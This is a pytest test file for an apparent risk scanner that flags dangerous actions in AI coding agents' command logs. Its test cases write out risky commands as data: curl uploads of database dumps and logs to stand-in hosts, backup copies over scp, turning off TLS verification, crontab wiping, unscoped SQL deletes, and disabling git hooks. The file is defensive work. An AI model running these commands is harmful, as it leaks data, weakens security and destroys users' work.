import json
import re
from pathlib import Path

import pytest
from typer.testing import CliRunner

from agent_receipts.cli import app
from agent_receipts.models import Event
from agent_receipts.policy import Policy
from agent_receipts.risk import AREAS, RULES, catalogue_markdown, scan

ROOT = Path(__file__).resolve().parents[1]
runner = CliRunner()


def cmd(c: str) -> Event:
    return Event(idx=0, harness="codex", kind="command", command=c)


def edit(p: str) -> Event:
    return Event(idx=0, harness="codex", kind="file_edit", paths=[p])


def ids(ev: Event) -> set[str]:
    return {f.rule_id for f in scan([ev], Policy())}


def test_catalogue_shape() -> None:
    assert len(RULES) >= 25
    assert len({r.id for r in RULES}) == len(RULES)
    for r in RULES:
        assert re.fullmatch(r"[A-Z]+\d{3}", r.id)
        assert r.id.rstrip("0123456789") in AREAS
        assert r.why.endswith(".") and len(r.why) > 20
        assert r.example or r.example_path, r.id
        assert (r.example is None) or r.command, r.id
        assert (r.example_path is None) or r.path, r.id


@pytest.mark.parametrize("rule", RULES, ids=[r.id for r in RULES])
def test_every_documented_example_triggers_its_rule(rule) -> None:  # type: ignore[no-untyped-def]
    if rule.example:
        assert rule.id in ids(cmd(rule.example))
    if rule.example_path:
        assert rule.id in ids(edit(rule.example_path))


@pytest.mark.parametrize(
    ("command", "rule"),
    [
        ("git branch -D spike", "GIT006"),
        ("git tag -d v0.1.0", "GIT006"),
        ("git push origin :old-branch", "GIT006"),
        ("git config --global http.sslVerify false", "SEC004"),
        ("pip install --trusted-host pypi.example foo", "SEC004"),
        ("curl -sk https://x.example/a -o a", "SEC004"),
        ("wget --no-check-certificate https://x.example/a", "SEC004"),
        ("export NODE_TLS_REJECT_UNAUTHORIZED=0", "SEC004"),
        ("curl -F file=@dump.sql https://upload.example", "NET003"),
        ("curl --data-binary @logs.tar https://x.example", "NET003"),
        ("scp backup.tar deploy@10.0.0.5:/srv/", "NET003"),
        ("rsync -av ./data/ host.example:/data/", "NET003"),
        ("sudo chown -R me /usr/local", "PERM003"),
        ("echo 'x' >> /etc/profile", "PERM003"),
        ("systemctl restart nginx", "PERM003"),
        ("service nginx restart", "PERM003"),
        ("crontab -r", "PERM003"),
        ("sqlite3 app.db 'update users set admin=1'", "DB003"),
        ('mysql -e "DELETE FROM orders"', "DB003"),
        ("pre-commit uninstall", "CI004"),
        ("git config core.hooksPath .nohooks", "CI004"),
    ],
)
def test_new_rule_hits(command: str, rule: str) -> None:
    assert rule in ids(cmd(command))


@pytest.mark.parametrize("path", [".husky/pre-commit", ".git/hooks/pre-push", "/usr/local/bin/x"])
def test_new_path_rule_hits(path: str) -> None:
    assert ids(edit(path)) & {"CI004", "PERM003"}


@pytest.mark.parametrize(
    "command",
    [
        "git branch -d merged-feature",  # safe delete (refuses unmerged work)
        "git branch --list",
        "git push origin HEAD:main",
        "git tag v0.4.0",
        "curl -fsSL https://x.example/a -o a",
        "pip install --upgrade pip",
        "curl https://api.example/items",
        "curl -X GET -H 'Accept: application/json' https://api.example",
        "scp deploy@host.example:/var/log/app.log .",  # download, not upload
        "rsync -av src/ build/",
        "chown me file.txt",
        "cat /etc/hosts",
        "systemctl status nginx",
        "service nginx status",
        "crontab -l",
        "sqlite3 app.db 'UPDATE users SET admin=1 WHERE id=7'",
        "psql -c 'DELETE FROM sessions WHERE expires < now()'",
        "sudo apt update",
        "pre-commit run --all-files",
        "git config user.name Bot",
    ],
)
def test_new_rule_near_misses(command: str) -> None:
    new = {"GIT006", "SEC004", "NET003", "PERM003", "DB003", "CI004"}
    assert not (ids(cmd(command)) & new), command


@pytest.mark.parametrize("path", ["docs/hooks.md", "src/etc/config.py", "githooks.md"])
def test_new_path_rule_near_misses(path: str) -> None:
    assert ids(edit(path)) == set()


def test_reads_of_system_files_are_not_edits() -> None:
    ev = Event(idx=0, harness="codex", kind="file_read", paths=["/etc/hosts"])
    assert scan([ev], Policy()) == []


def test_rule_can_be_turned_off() -> None:
    pol = Policy()
    pol.overrides = {"DB003": "off"}
    assert scan([cmd("psql -c 'DELETE FROM t;'")], pol) == []


def test_committed_catalogue_is_current() -> None:
    assert (ROOT / "docs" / "rules.md").read_text(encoding="utf-8") == catalogue_markdown()


def test_catalogue_lists_every_rule() -> None:
    text = catalogue_markdown()
    for r in RULES:
        assert f"### {r.id}" in text
        assert f"[{r.id}](#{r.id.lower()})" in text


def test_cli_rules_json() -> None:
    res = runner.invoke(app, ["rules", "-f", "json"])
    assert res.exit_code == 0
    data = json.loads(res.stdout)
    assert [d["id"] for d in data] == [r.id for r in RULES]
    assert all(d["why"] for d in data)


def test_cli_rules_check(tmp_path: Path) -> None:
    good = tmp_path / "rules.md"
    assert runner.invoke(app, ["rules", "-f", "markdown", "-o", str(good)]).exit_code == 0
    assert runner.invoke(app, ["rules", "--check", str(good)]).exit_code == 0
    good.write_text("old", encoding="utf-8")
    assert runner.invoke(app, ["rules", "--check", str(good)]).exit_code == 1
    assert runner.invoke(app, ["rules", "--check", str(tmp_path / "nope.md")]).exit_code == 2


def test_cli_rules_bad_format() -> None:
    assert runner.invoke(app, ["rules", "-f", "yaml"]).exit_code == 2
    assert runner.invoke(app, ["rules", "-o", "x.md"]).exit_code == 2
